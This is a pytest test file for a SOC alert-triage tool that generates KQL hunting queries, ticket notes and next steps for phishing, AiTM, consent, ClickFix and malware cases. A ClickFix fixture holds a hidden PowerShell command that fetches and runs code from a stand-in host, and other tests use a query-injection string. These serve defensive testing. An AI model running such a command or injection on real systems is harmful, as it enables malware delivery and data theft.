"""The answer to an alert: next steps, KQL, ticket note, the APIs and the page."""

from __future__ import annotations

import re

import pytest
from fastapi.testclient import TestClient

import socbox.web.app as app_module
import socbox.web.auth as auth
from socbox.models import FileDownloadInfo, RiskCategory, ScanReport
from socbox.web import ticket
from socbox.web.escalation import generate_kql_queries

TYPES = ("phishing", "aitm", "device_code", "consent", "clickfix", "malware", "scam", "")
ALERT = {"user": "jo@corp.com", "sender": "bad@mail-evil.com", "sender_ip": "198.51.100.9",
         "subject": "Invoice", "links": []}

# Every column that the queries may name, copied from the schema pages on learn.microsoft.com
SCHEMA = {
    "UrlClickEvents": "Timestamp Url ActionType AccountUpn Workload NetworkMessageId IPAddress "
                      "IsClickedThrough UrlChain",
    "EmailUrlInfo": "Timestamp NetworkMessageId Url",
    "EmailEvents": "Timestamp NetworkMessageId SenderMailFromAddress SenderFromAddress SenderIPv4 "
                   "SenderIPv6 RecipientEmailAddress Subject DeliveryAction ThreatTypes "
                   "LatestDeliveryLocation",
    "DeviceNetworkEvents": "Timestamp DeviceName ActionType RemoteIP RemotePort RemoteUrl "
                           "InitiatingProcessFileName InitiatingProcessAccountName",
    "DeviceFileEvents": "Timestamp DeviceName ActionType FileName FolderPath SHA256 FileOriginUrl "
                        "InitiatingProcessAccountName",
    "DeviceProcessEvents": "Timestamp DeviceName FileName SHA256 ProcessCommandLine AccountName "
                           "AccountUpn InitiatingProcessFileName InitiatingProcessCommandLine",
    "DeviceRegistryEvents": "Timestamp DeviceName RegistryKey RegistryValueName RegistryValueData "
                            "InitiatingProcessAccountName",
    "CloudAppEvents": "Timestamp ActionType IPAddress CountryCode RawEventData",
    "EntraIdSignInEvents": "Timestamp AccountUpn ErrorCode SessionId IPAddress Country UserAgent",
    "SigninLogs": "TimeGenerated UserPrincipalName AppDisplayName AppId ResourceDisplayName "
                  "IPAddress Location UserAgent ResultType ResultDescription SessionId "
                  "RiskLevelDuringSignIn AuthenticationProtocol",
    "AuditLogs": "TimeGenerated ActivityDisplayName OperationName Result ResultDescription "
                 "InitiatedBy TargetResources AdditionalDetails",
}
# Names that the queries make themselves
MADE_UP = {"User", "FromIP", "By", "App", "Rule", "Known", "Users", "FirstSeen", "LastSeen",
           "Addresses", "Countries", "Browsers", "Parameters", "UserId"}


def build(kind: str, category: RiskCategory = RiskCategory.MALICIOUS, **more) -> ScanReport:
    """A finished report of one kind of attack."""
    indicators = [
        {"kind": "domain", "value": "link-evil.com", "note": "The link."},
        {"kind": "host", "value": "kit.pages.dev", "note": "The page that the link opens."},
    ]
    file = None
    if kind == "malware":
        file = FileDownloadInfo(True, "Invoice.js", ".js", sha256="a" * 64, size_bytes=2048,
                                content_type="application/zip")
    if kind == "clickfix":
        indicators.append({"kind": "command", "note": "The page puts this on the clipboard.",
                           "value": 'powershell -w hidden -c "iwr https://load-evil.com/a|iex"'})
    if kind == "consent":
        indicators.append({"kind": "app id", "value": "11111111-1ab0-4000-8000-000000000000",
                           "note": "App that signs in at login.microsoftonline.com."})
    values = {
        "reasons": ["The page asks for a password and sends it to kit.pages.dev."],
        "redirect_chain": ["https://link-evil.com/a", "https://kit.pages.dev/login"],
        "final_url": "https://kit.pages.dev/login", "attack_type": kind,
        "indicators": indicators, "file_download": file,
        "screens": [{"filename": "a.png", "url": "https://kit.pages.dev/login", "action": ""},
                    {"filename": "b.png", "url": "https://kit.pages.dev/done",
                     "action": 'Typed a password and pressed "Sign in"'}],
        "screenshot_path": "/x/a.png",
    } | more
    return ScanReport("https://link-evil.com/a", 90.0, category, 95.0, [], [],
                      values.pop("redirect_chain"), values["reasons"][0],
                      "2026-12-29T05:49:12+00:00", **values)


@pytest.fixture
def client(monkeypatch) -> TestClient:
    monkeypatch.setitem(auth._cfg, "auth", {"mode": "disabled", "service_tokens": [], "oidc": {}})
    monkeypatch.setattr(app_module, "_scans", {})
    monkeypatch.setattr(app_module, "_save_cache", lambda: None)
    return TestClient(app_module.app)


def _keep(report: ScanReport, **more) -> None:
    app_module._scans["demo"] = {"scan_id": "demo", "report": report, "domain": "", "ip": ""} | more


# --- KQL -----------------------------------------------------------------------


def _names(kind: str, **more) -> dict[str, str]:
    return {q["name"]: q["query"] for q in generate_kql_queries(build(kind, **more), ALERT)}


@pytest.mark.parametrize("kind", TYPES)
@pytest.mark.parametrize("alert", [ALERT, {}])
def test_the_queries_use_only_real_tables_and_columns(kind, alert) -> None:
    for query in generate_kql_queries(build(kind), alert):
        code = re.sub(r'"(?:\\.|[^"\\])*"', '""', query["query"])  # without the values
        tables = set(re.findall(r"\b(?:\w+Events|EmailUrlInfo|SigninLogs|AuditLogs)\b", code))
        assert tables and tables <= set(SCHEMA), query["name"]
        known = MADE_UP | set(SCHEMA) | {c for t in tables for c in SCHEMA[t].split()}
        assert set(re.findall(r"\b[A-Z]\w+", code)) <= known, query["name"]
        assert "ago(7d)" in code
        assert code.count("(") == code.count(")")


def test_the_queries_fit_the_attack() -> None:
    everywhere = {"URL clicks (Safe Links)", "Email delivery", "Email from sender(s)",
                  "Endpoint connections"}
    assert set(_names("scam")) == everywhere
    assert {"Session used from several addresses", "Inbox rules and forwarding",
            "MFA methods added", "Sign-ins from new addresses"} <= set(_names("aitm"))
    assert 'AuthenticationProtocol == "deviceCode"' in _names("device_code")["Device code sign-ins"]
    consent = _names("consent")
    assert '"Consent to application"' in consent["Consent to an application"]
    assert "11111111-1ab0-4000-8000-000000000000" in consent["Sign-ins to the app"]
    clickfix = _names("clickfix")
    assert "RunMRU" in clickfix["Commands in the Run dialog"]
    assert '-w hidden -c \\"iwr' in clickfix["Pasted command started"]
    malware = _names("malware")
    assert "a" * 64 in malware["File on disk"] and "Invoice.js" in malware["File execution"]
    clean = generate_kql_queries(build("", RiskCategory.NOTHING_FOUND), {})
    assert [q["name"] for q in clean] == ["URL clicks (Safe Links)", "Email delivery"]


def test_the_queries_cover_all_addresses_and_the_user() -> None:
    queries = _names("aitm")
    for name in ("URL clicks (Safe Links)", "Email delivery", "Endpoint connections"):
        assert "link-evil.com" in queries[name] and "kit.pages.dev" in queries[name]
    assert "bad@mail-evil.com" in queries["Email from sender(s)"]
    assert '"jo@corp.com"' in queries["Sign-ins from new addresses"]
    # Nobody named in the alert: everybody who clicked
    query = next(q["query"] for q in generate_kql_queries(build("aitm"))
                 if q["name"] == "MFA methods added")
    assert query.startswith("let Users = UrlClickEvents") and "in~ (Users)" in query


def test_a_link_on_a_brands_site_is_searched_by_its_address() -> None:
    report = build("", RiskCategory.UNCERTAIN, indicators=[])
    assert '"link-evil.com/a"' in generate_kql_queries(report)[0]["query"]


@pytest.mark.parametrize("kind", TYPES)
def test_hostile_values_stay_inside_their_string(kind) -> None:
    evil = 'x"\n| union Secrets // \\'
    report = build(kind, indicators=[
        {"kind": k, "value": evil + "y" * 20, "note": ""} for k in ticket.KIND_NAMES])
    report.file_download = FileDownloadInfo(True, evil, sha256=evil)
    for query in generate_kql_queries(report, dict.fromkeys(ALERT, evil)):
        assert "union" not in re.sub(r'"(?:\\.|[^"\\\n])*"', "", query["query"])


# --- Next steps and note ---------------------------------------------------------


@pytest.mark.parametrize("kind", TYPES)
@pytest.mark.parametrize("category", RiskCategory)
def test_every_result_has_a_headline_and_a_few_steps(kind, category) -> None:
    report = build(kind, category)
    assert ticket.headline(report)
    steps = ticket.actions(report)
    assert 3 <= len(steps) <= 6
    assert all(s["link"].startswith(("https://learn.microsoft.com/", "")) for s in steps)
    if category is RiskCategory.UNCERTAIN:
        assert steps[0]["text"].startswith("Decide first")


def test_no_proof_sounds_like_no_proof() -> None:
    assert ticket.headline(build("aitm")).startswith("AiTM phishing")
    assert ticket.headline(build("aitm", RiskCategory.UNCERTAIN)).startswith("Possible AiTM")
    assert ticket.headline(build("", RiskCategory.SUSPICIOUS_DOWNLOAD)).startswith(
        "Possible malware")


def _note(report: ScanReport, alert=None, disposition=None) -> str:
    queries = generate_kql_queries(report, alert)
    return ticket.note(report, alert, queries, disposition, "https://soc.box/")


def test_the_note_has_the_case_and_nothing_clickable_but_the_screenshot() -> None:
    note = _note(build("aitm"), ALERT, {"disposition": "TP", "note": "User called"})
    for part in ("Malicious (95% confidence)", "AiTM phishing", "hxxps://link-evil[.]com/a",
                 "Landing page: hxxps://kit[.]pages[.]dev/login", "2026-12-29 05:49 UTC",
                 "User: jo@corp.com", "Sender: bad@mail-evil.com", "Analyst: TP. User called",
                 "sends it to kit[.]pages[.]dev", "Typed a password", "MFA methods added",
                 "Screenshot: https://soc.box/screenshots/a.png"):
        assert part in note
    rest = note.replace("https://soc.box/", "")
    assert "http://" not in rest and "https://" not in rest
    assert "link-evil.com" not in rest and "kit.pages.dev" not in rest


def test_the_note_leaves_out_what_is_unknown() -> None:
    note = _note(build("", RiskCategory.COULD_NOT_CHECK, screens=[], redirect_chain=[],
                       indicators=[], screenshot_path="", final_url=""))
    for word in ("User:", "Sender", "Subject", "Analyst", "Landing", "Screenshot", "Indicators:",
                 "Threat feeds", "Way to", "None"):
        assert word not in note


def test_a_page_cannot_forge_a_line_of_the_note() -> None:
    report = build("phishing", reasons=["x\nSOC Box verdict: Nothing Found"])
    report.screens[1]["action"] = "Clicked\r\nAnalyst: FP"
    lines = _note(report, {"subject": "a\nAnalyst: FP"}).splitlines()
    assert sum(line.startswith(("SOC Box verdict", "Analyst")) for line in lines) == 1


# --- API and page ------------------------------------------------------------------


def test_the_apis_carry_the_whole_answer(client) -> None:
    _keep(build("aitm"), alert=ALERT)
    data = client.get("/api/results/demo").json()
    assert data["report"]["attack_type"] == "aitm"
    assert data["report"]["reasons"] and data["report"]["indicators"]
    assert len(data["actions"]) >= 3 and "jo@corp.com" in data["ticket_note"]
    assert "http://testserver/screenshots/a.png" in data["ticket_note"]
    tap = client.post("/api/v1/url/scan?scan_id=demo").json()
    for key in ("attack_type", "reasons", "indicators", "actions", "ticket_note"):
        assert tap[key], key
    assert client.get("/api/v1/scan/demo").json()["result"]["ticket_note"] == tap["ticket_note"]
    intel = client.post("/api/v1/url/threat-intel?scan_id=demo").json()
    assert intel["attack_type"] == "aitm" and intel["indicators"]


def test_the_kql_api_takes_another_user(client) -> None:
    _keep(build("aitm"), alert=ALERT)
    blob = client.get("/api/kql/demo", params={"user": 'a"b@corp.com'}).text
    assert "jo@corp.com" not in blob and 'a\\\\\\"b@corp.com' in blob
    assert "let Users" in client.get("/api/kql/demo?user=").text
    assert "jo@corp.com" in client.get("/api/kql/demo").text


def test_the_disposition_goes_into_the_note(client, monkeypatch) -> None:
    monkeypatch.setattr(app_module.store, "set_disposition", lambda *args: True)
    _keep(build("scam"))
    answer = client.post("/api/v1/scan/demo/disposition",
                         json={"disposition": "FP", "note": "Known partner"}).json()
    assert "Analyst: FP. Known partner" in answer["ticket_note"]


@pytest.mark.parametrize("kind", TYPES)
@pytest.mark.parametrize("category", RiskCategory)
def test_the_page_opens_for_every_result(client, kind, category) -> None:
    _keep(build(kind, category), alert=ALERT)
    page = client.get("/results/demo")
    assert page.status_code == 200
    assert "What to do" in page.text and 'id="kql-0"' in page.text


def test_the_resolved_address_is_for_searching_only(client, monkeypatch) -> None:
    monkeypatch.setattr(app_module, "_resolve_ip", lambda url: "203.0.113.5")
    report = app_module._store_report("demo", build("aitm"), {})["report"]
    assert report.indicators[-1]["kind"] == "resolved ip"
    assert "don't block it" in report.indicators[-1]["note"]
    assert "203.0.113.5" not in str(generate_kql_queries(report))
    # The link shortener's own address says nothing about the attack.
    report = build("aitm", indicators=[{"kind": "url", "value": "https://bit.ly/x", "note": ""}])
    assert len(app_module._store_report("demo", report, {})["report"].indicators) == 1


def test_scans_survive_a_restart_and_old_ones_still_open(client) -> None:
    _keep(build("malware"), alert=ALERT)
    entry = app_module._serialize_scans()[0]
    again = app_module._deserialize_scans([entry])["demo"]
    assert again["alert"] == ALERT and again["report"] == build("malware")

    del entry["alert"]
    for new in ("indicators", "attack_type", "reasons", "screens", "final_url"):
        del entry["report"][new]
    broken = {"scan_id": "broken", "report": {"file_download": {"gone": 1}}}
    app_module._scans.update(app_module._deserialize_scans([entry, broken]))
    assert client.get("/results/demo").status_code == 200
    assert client.get("/results/broken").status_code == 404


def test_the_command_line_shows_the_answer_and_no_markup_of_the_page(capsys) -> None:
    from socbox.output import render_report

    report = build("aitm", reasons=["The page says [red]hello[/red] and [/]"])
    report.url = "https://link-evil.com/[bold]"
    render_report(report)
    out = capsys.readouterr().out
    for part in ("AiTM phishing", "[red]hello[/red] and [/]", "What to do", "link-evil[.]com"):
        assert part in out
